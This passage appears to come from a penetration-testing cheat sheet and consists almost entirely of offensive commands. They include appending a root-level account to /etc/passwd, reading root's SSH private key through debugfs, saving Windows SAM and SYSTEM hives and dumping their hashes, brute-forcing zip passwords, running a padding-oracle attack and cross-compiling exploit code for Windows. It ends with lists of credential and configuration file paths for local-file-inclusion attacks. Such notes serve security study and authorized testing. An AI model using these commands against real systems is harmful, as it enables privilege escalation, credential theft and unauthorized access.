rdesktop -g 85% -r disk:share=/var/www -r clipboard:CLIPBOARD -u user -p pass <ip>

# Add root user to passwd
echo 'r00t:$(openssl passwd foo):0:0:r00t:/root:/bin/bash' >> /etc/passwd

# Disk permissions (if in disk group)
debugfs /dev/sda1
debugfs: cat /root/.ssh/id_rsa

# JWT token usage
curl -s http://<ip>:3000/ -H 'Authorization: Bearer <token>'

# Dump registry hashes
reg save hklm\sam C:\sam
reg save hklm\system C:\system
python secretsdump.py -sam sam -system system LOCAL

# Zip brute force
fcrackzip -v -u -D -p rockyou.txt file.zip

# Padding oracle
padbuster http://target/index.php?cookie=<cookie> <cookie> 8 -encoding 0
```

### Compiling for Windows on Linux

```bash
# Install
apt-get install mingw-w64

# Compile
x86_64-w64-mingw32-gcc exploit.c -o exploit64.exe
i686-w64-mingw32-gcc exploit.c -o exploit32.exe -lws2_32

# Cross-compile
gcc -m32 -o output32 exploit.c
gcc -m64 -o output64 exploit.c
```

### Common File Locations (Windows LFI)

```
C:\Windows\repair\SAM
C:\Windows\System32\config\SAM
C:\Windows\System32\config\SYSTEM
C:\Windows\Panther\Unattended.xml
C:\inetpub\wwwroot\web.config
C:\xampp\mysql\bin\my.ini
C:\xampp\php\php.ini
C:\Program Files\FileZilla Server\FileZilla Server.xml
```

### Common File Locations (Linux LFI)

```
/etc/passwd
/etc/shadow
/etc/crontab
/root/.ssh/id_rsa
/var/log/apache2/access.log
/var/log/auth.log
/proc/self/environ
/proc/self/fd/<n>
```
